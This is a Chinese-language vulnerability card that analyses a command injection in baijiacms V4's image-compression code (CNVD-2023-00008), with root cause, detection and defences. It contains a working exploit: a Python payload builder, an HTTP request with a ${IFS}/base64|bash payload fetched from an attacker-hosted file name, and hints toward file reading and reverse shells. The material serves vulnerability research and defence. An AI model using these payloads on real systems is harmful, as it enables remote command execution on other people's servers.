---
id: web-php-rce-baijiacms-filesave-extension-command-injection
title: baijiacms file_save 图片压缩命令注入：URL 扩展名（含 ; 与 ${IFS}）拼进 system('convert ...') 执行任意命令（CNVD-2023-00008）
type: scenario
domain: web
path: web/php/rce
technique: baijiacms-filesave-extension-command-injection
aliases:
- baijiacms RCE
- CNVD-2023-00008
- file_save 命令注入
- convert 命令注入
- whoami.; payload
tags:
- php
- baijiacms
- command-injection
- cms
- convert
- filename
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: baijiacms V4（原文所用代码库）
verification:
  verified_by: verifier-V762
  verified_at: '2026-11-14T15:51:06+08:00'
  notes: 已对照原文与img21-28核对：pathinfo()取whoami.后整段为扩展名（img27）、file_save line654 system('convert'.$quality_command.$file_full_path...)、img26/28变量、payload whoami.;echo${IFS}<b64>|base64${IFS}-d|bash;、img24 ping回显、img21 base64解码均一致；修正：pathinfo表述精确到basename最后一个点、触发条件与结论去掉『无需登录/未授权』（原文请求带PHPSESSID，登录态未说明）。与上传卡为同一入口两个不同 sink（文件写入 vs system 命令注入），不合并。未复跑环境。
---

## 一句话结论

baijiacms V4 的 `file_save()`（includes/baijiacms/common.inc.php）在开启图片压缩时执行 `system('convert'.$quality_command.' '.$file_full_path.' '.$file_full_path)`，而 `$file_full_path` 中的扩展名来自 `pathinfo($url, PATHINFO_EXTENSION)`、完全由攻击者通过 `op=fetch` 的 `url` 控制；把扩展名写成 `;echo${IFS}<base64>|base64${IFS}-d|bash;` 这类形式（无空格、无引号依赖），分号即可把命令拆开执行，命令输出随 HTTP 响应回显，构成远程命令执行（原文未说明是否需要登录态）。

## 原理

- **可控数据如何进入命令**：`fetch_net_file_upload($url)` 中 `$extention = pathinfo($url, PATHINFO_EXTENSION)`——对 URL 的 basename 取最后一个 `.` 之后的**全部内容**（本 payload 中即 `whoami.` 之后的整段 `;echo...`），包括 `;`、`|`、`$`、`{}` 等 shell 元字符。随后 `$extpath = "{$extention}/" . date('Y/m/')`、`$filename = random(15).".{$extention}"`、`$file_full_path = WEB_ROOT . $path . $extpath . $filename`，扩展名被拼进目录名、文件名和最终完整路径。
- **拼接点**：`file_save()` 里当 `$settings['image_compress_openscale']` 为真时：
  ```php
  system('convert'.$quality_command.' '.$file_full_path.' '.$file_full_path);
  ```
  `$file_full_path` 未做任何 shell 转义（`escapeshellarg`/`escapeshellcmd` 都没有），其中的 `;` 会被 `/bin/sh` 解释为命令分隔符，`|` 为管道，`${IFS}` 由 bash 展开为空格。
- **为什么能无空格、无引号构造命令**：URL/文件名里不能直接带空格，用 `${IFS}` 代替；命令本身先 base64 编码，运行时通过 `echo${IFS}<b64>|base64${IFS}-d|bash` 管道还原执行，避免在文件名里出现敏感命令字面量与引号。
- **为什么命令一定会执行**：`convert` 本身的参数是残缺路径（含分号），会报错，但 `;` 之后的注入命令照常由 shell 依次执行；文章本地复现中 `ping -c 4 www.baidu.com` 的输出（解析到 www.a.shifen.com 的 ICMP 回显）完整出现在 HTTP 响应里。
- **前置条件**：`image_compress_openscale`（后台图片压缩开关）开启，且 `image_compress_scale` 可被读出用于拼 `-quality`；文章环境默认开启（调试断点显示 `$scal = "100"`）。触发入口与任意文件上传相同：`mod=site&act=public&do=file&op=fetch&url=...`。
- **为什么攻击者能取到「带 payload 的 URL」**：`file_get_contents($url)` 必须成功才会走到 `file_save`，因此攻击者在自己控制的 HTTP 服务上放一个文件名就是 payload 的文件（如 `whoami.;echo${IFS}...|bash;`），让 `url` 指向它，既满足下载成功、又让 `pathinfo` 取到恶意扩展名。

## 触发条件

- 目标为 baijiacms V4，`includes/baijiacms/common.inc.php` 的 `file_save()` 可达（附件接口 `op=fetch` 位于 public 模块；原文请求带站点 PHPSESSID，是否需要登录态未说明）。
- 后台设置 `image_compress_openscale` 开启（使用 ImageMagick `convert` 做图片压缩）。
- 服务端能访问攻击者控制的 URL（`allow_url_fopen` 开启、可出站），且 `url` 参数未被额外白名单限制。
- Web 进程对 `attachment/` 有写权限（`mkdirs`/`file_put_contents` 需要）。

## 利用步骤

1. 准备命令并 base64：`cmd="ping -c 4 www.baidu.com"`，`b64=$(echo -n "$cmd"|base64)`；替换空格为 `${IFS}`，得到 `echo${IFS}${b64}|base64${IFS}-d|bash`。
2. 在自己的 HTTP 根目录创建文件名恰为 `<任意名>.;echo${IFS}${b64}|base64${IFS}-d|bash;` 的文件（内容随意），启动服务（如 `python3 -m http.server 9999`）。
3. 发送：`GET /baijiacms/index.php?mod=site&act=public&do=file&op=fetch&url=http://attacker:9999/<payload文件名>&status=1&beid=1`。
4. 观察 HTTP 响应：`system()` 的 stdout 直接进入响应体（文章为 ping 的统计输出），确认命令执行；替换命令即可读文件/反弹 shell。

## PoC

```python
import base64
cmd = "ping -c 4 www.baidu.com"
b64 = base64.b64encode(cmd.encode()).decode()
payload = f"echo {b64}|base64 -d|bash".replace(" ", "${IFS}")
name = "whoami"   # 任意前缀
print(f"{name}.;{payload};")   # 作为远程服务器上的文件名
```

```http
GET /baijiacms/index.php?mod=site&act=public&do=file&op=fetch&url=http://127.0.0.1:9999/whoami.;echo${IFS}cGluZyAtYyA0IHd3dy5iYWlkdS5jb20=|base64${IFS}-d|bash;&status=1&beid=1 HTTP/1.1
Host: target
```

执行后 `$extention` 为 `;echo${IFS}cGluZyAtYyA0IHd3dy5iYWlkdS5jb20=|base64${IFS}-d|bash;`，`system()` 实际执行：

```text
convert -quality 100 <path>;echo${IFS}...|base64${IFS}-d|bash;<path>;echo${IFS}...|base64${IFS}-d|bash;
```

响应体返回 `ping` 的输出（4 packets transmitted, 4 received），证明 RCE。

## 变体与关联

- **同函数另一后果**：不触发命令注入时，同一 `fetch_net_file_upload`/`file_save` 还能把任意后缀文件写到 Web 目录形成 webshell，见 [[web-generic-file-upload-baijiacms-fetch-net-file-upload-arbitrary-extension]]。
- **命令注入通用技巧**：`${IFS}` 替代空格、`$IFS$9`、`{cat,/etc/passwd}`、base64 管道还原；`;` 被过滤时用 `|`、`&&`、换行。
- **同类案例**：[[web-php-rce-elfinder-imgrotate-filename-command-injection]]（上传文件名进入 `system` 未加引号）、[[web-php-rce-codefever-email-command-injection]]（参数拼进 exec）。
- **审计要点**：全项目搜索 `system(`/`exec(`/`popen(`，回溯参数是否含用户可控的文件名/扩展名；图处理（ImageMagick convert）与压缩命令是文件名注入的高发点。

## 检测与防御

- 检测：`op=fetch` 的 `url` 中出现 `;`、`|`、`${IFS}`、`base64` 等 shell 特征；HTTP 响应体异常出现命令输出（ping/uid 等）；`attachment/` 下出现带分号/管道符的目录或文件名。
- 防御：`system()` 参数全部经 `escapeshellarg()` 处理；文件名/扩展名白名单化（只允许 `[A-Za-z0-9]`），禁止扩展名参与目录/文件名拼接；`file_save` 改为 PHP 原生图像库压缩；升级到修复版本；`attachment/` 目录禁止脚本执行。
